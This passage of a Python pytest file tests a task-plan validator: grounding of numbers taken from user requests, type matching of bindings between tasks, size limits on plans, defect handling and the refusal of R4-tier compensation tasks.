    assert (await rig.validator.validate(draft, make_ctx(), source="planner", grounding=COMPARE)).valid
    example = PlanExample(
        request="Compare sales for Q2 and Q3", entities={"periods": ["2026-Q2"]}, tasks=draft.tasks
    )
    planner_input = PlannerInput(
        request_id="req_1",
        tenant_id="acme",
        user_goal="Compare sales for Q2 and Q3",
        locale="en",
        entities={"periods": EntityValue(type="rt.quarter", value=["2026-Q2"], raw="Q2")},
        candidate_capabilities=[
            PlannerCapability(
                capability_id="rt.sales.read",
                version="1.0.0",
                title="Revenue",
                description="d",
                input_schema={},
                output_schema={},
            )
        ],
        examples=[example],
        constraints=PlannerConstraints(
            max_tasks=8, max_parallel_tasks=3, max_agent_hops=4, max_runtime_seconds=120
        ),
    )
    assert planner_input.previous_errors == []
    with pytest.raises(ValidationError):
        PlannerInput.model_validate({**planner_input.model_dump(), "examples": [example.model_dump()] * 4})


# ================================================================================ numbers in the request


def amount_rig(settings: Settings, tmp_path: Path) -> Rig:
    amount = capability("testing.amount.run", input_schema="schemas/amount-in.json")
    schema = object_schema({"amount": {"type": "number"}}, ["amount"])
    return Rig(settings, copy_of_testing_pack(tmp_path, amount, schemas={"amount-in.json": schema}), ROUTING)


@pytest.mark.parametrize(
    ("words", "value", "grounded"),
    [
        ("Show orders above 1,000.", 1000, True),
        ("Alert me below -5 degrees", -5, True),
        ("Show rows 5-10", -10, False),
        ("Show rows 5-10", 10, True),
    ],
)
async def test_a_number_the_user_typed_grounds_a_literal(
    settings: Settings, tmp_path: Path, words: str, value: int, grounded: bool
) -> None:
    rig = amount_rig(settings, tmp_path)
    report = await rig.check(
        task("a", "testing.amount.run", input={"amount": value}), **_planner("testing.amount.run", text=words)
    )
    assert report.valid is grounded
    if not grounded:
        assert (
            codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "amount"
        )


# ============================================================================== check 9: types that meet


def typed_rig(settings: Settings, tmp_path: Path, produced: dict[str, Any], taken: dict[str, Any]) -> Rig:
    producer = capability("testing.make.run", output_schema="schemas/make-out.json")
    consumer = capability("testing.take.run", input_schema="schemas/take-in.json")
    schemas = {
        "make-out.json": object_schema(
            {
                "value": produced,
                "rows": {"type": "array", "items": produced},
                "open": {"type": "object", "additionalProperties": True},
            }
        ),
        "take-in.json": object_schema({"value": taken}),
    }
    return Rig(settings, copy_of_testing_pack(tmp_path, producer, consumer, schemas=schemas), ROUTING)


async def _bound(rig: Rig, path: str) -> PlanValidationReport:
    return await rig.check(
        task("make", "testing.make.run", input={"text": "x"}),
        task("take", "testing.take.run", input_bindings={"value": bind("make", path)}),
    )


@pytest.mark.parametrize(
    ("produced", "taken", "path", "meets"),
    [
        ({"type": "number"}, {"type": "number"}, "$.value", True),
        ({"type": "string"}, {"type": "number"}, "$.value", False),
        ({"type": "integer"}, {"type": "number"}, "$.value", True),
        ({"type": "number"}, {"type": "integer"}, "$.value", True),
        ({"type": ["number", "null"]}, {"type": "number"}, "$.value", True),
        ({"type": "null"}, {"type": "number"}, "$.value", False),
        ({"type": "number"}, {"type": ["string", "null"]}, "$.value", False),
        ({"type": "boolean"}, {"type": "number"}, "$.rows[0]", False),
        ({"type": "number"}, {"type": "number"}, "$.rows[0]", True),
        ({"type": "number"}, {"type": "number"}, "$", False),  # the whole object into a number
        ({"type": "number"}, {"type": "array"}, "$.rows", True),
    ],
)
async def test_a_bound_type_must_be_able_to_meet_the_argument(
    settings: Settings,
    tmp_path: Path,
    produced: dict[str, Any],
    taken: dict[str, Any],
    path: str,
    meets: bool,
) -> None:
    report = await _bound(typed_rig(settings, tmp_path, produced, taken), path)
    if meets:
        assert report.valid, report.issues
        return
    assert codes(report) == ["plan.binding_invalid"] and reasons(report) == ["type_mismatch"]
    details = report.issues[0].details
    assert details["argument"] == "value" and details["field"] == "input_bindings"
    assert isinstance(details["expected"], list) and isinstance(details["actual"], list)


@pytest.mark.parametrize(
    ("produced", "taken", "path"),
    [
        ({"type": "string"}, {}, "$.value"),  # the argument declares no type
        ({}, {"type": "number"}, "$.value"),  # the output declares none
        ({"anyOf": [{"type": "string"}]}, {"type": "number"}, "$.value"),  # branches
        ({"type": "string"}, {"anyOf": [{"type": "number"}]}, "$.value"),
        ({"type": "string"}, {"type": "number"}, "$.open.anything"),  # a path into an open object
        ({"type": "strange"}, {"type": "number"}, "$.value"),  # a type name this check does not read
    ],
)
async def test_an_uncertain_type_is_not_a_mismatch(
    settings: Settings, tmp_path: Path, produced: dict[str, Any], taken: dict[str, Any], path: str
) -> None:
    report = await _bound(typed_rig(settings, tmp_path, produced, taken), path)
    assert "type_mismatch" not in reasons(report), report.issues


async def test_a_compensation_binding_of_the_wrong_type(settings: Settings, tmp_path: Path) -> None:
    b = pack_builder(tmp_path, "valid_action")
    rig = Rig(settings, b.root)
    create = task(
        "create",
        "collections.promise.create",
        input={"case_id": "c1", "case_version": 3, "amount": 100, "due_date": "2027-01-15"},
        compensation={
            "capability_id": "collections.promise.cancel",
            "input_bindings": {"promise_id": bind("create", "$")},
        },
    )
    report = await rig.check(create)
    assert [(i.code, i.details["reason"], i.details["field"]) for i in report.issues] == [
        ("plan.binding_invalid", "type_mismatch", "compensation")
    ]


# ============================================================================== ceilings, defects, R4


async def test_a_plan_of_more_than_200_tasks_is_too_large(rig: Rig) -> None:
    report = await rig.check(*(task(f"t{i}", "testing.echo.run", input={"text": "x"}) for i in range(201)))
    assert [(i.code, i.details) for i in report.issues] == [
        ("plan.schema_invalid", {"reason": "too_large", "limit": "tasks", "value": 201, "allowed": 200})
    ]
    assert rig.recorder.records == []


async def test_a_plan_larger_than_1_mib_is_too_large(rig: Rig) -> None:
    report = await rig.check(
        *(task(f"t{i}", "testing.echo.run", input={"text": "x" * 9_000}) for i in range(120))
    )
    assert [(i.code, i.details["reason"], i.details["limit"]) for i in report.issues] == [
        ("plan.schema_invalid", "too_large", "bytes")
    ]
    fits = await rig.check(task("t", "testing.echo.run", input={"text": "x" * 9_000}))
    assert fits.valid


async def test_a_defect_in_the_graph_is_check_failed(rig: Rig, monkeypatch: pytest.MonkeyPatch) -> None:
    def broken(tasks: object) -> object:
        raise RuntimeError("graph")

    monkeypatch.setattr(validator_module, "levels", broken)
    report = await rig.check(
        task("a", "testing.echo.run", input={"text": "x"}),
        task("Bad", "testing.echo.run", input={"text": "x"}),
    )
    # What checks 1 and 2 found, and the defect: never an exception out of `validate`.
    assert [(i.code, i.details["reason"]) for i in report.issues] == [
        ("plan.schema_invalid", "task_id_pattern"),
        ("plan.schema_invalid", "check_failed"),
    ]
    assert report.issues[1].details["check"] == 7 and rig.recorder.records == []


async def test_a_compensation_of_tier_r4(settings: Settings, tmp_path: Path) -> None:
    undo = capability("testing.undo.r4", tier="R4")
    rig = Rig(settings, copy_of_testing_pack(tmp_path, undo), ROUTING)
    report = await rig.check(
        task(
            "w",
            "testing.write.run",
            input={"text": "x"},
            compensation={"capability_id": "testing.undo.r4", "input": {"text": "x"}},
        )
    )
    # A compensation becomes an `undo_` task, and check 12 refuses it. Policy — whose baseline refuses R4 to
    # everyone (`risk.r4_restricted`) — is asked last, and not at all of a plan another check refused.
    assert [(i.code, i.details) for i in report.issues] == [
        ("plan.forbidden_content", {"reason": "r4_task", "field": "compensation"}),
    ]
    assert rig.decisions() == []


async def test_normalise_refuses_a_report_of_another_task_count(rig: Rig) -> None:
    plan = Plan.model_validate(
        {"plan_id": "p", "goal": "g", "execution_mode": "workflow", "tasks": list(THREE_TASKS)}
    )
    report = await rig.validator.validate(plan, make_ctx(), source="workflow_manifest")
    assert rig.validator.normalise(plan, report).tasks
    with pytest.raises(ValueError, match="does not belong"):
        rig.validator.normalise(
            plan, report.model_copy(update={"estimated": {**report.estimated, "tasks": 4}})
        )
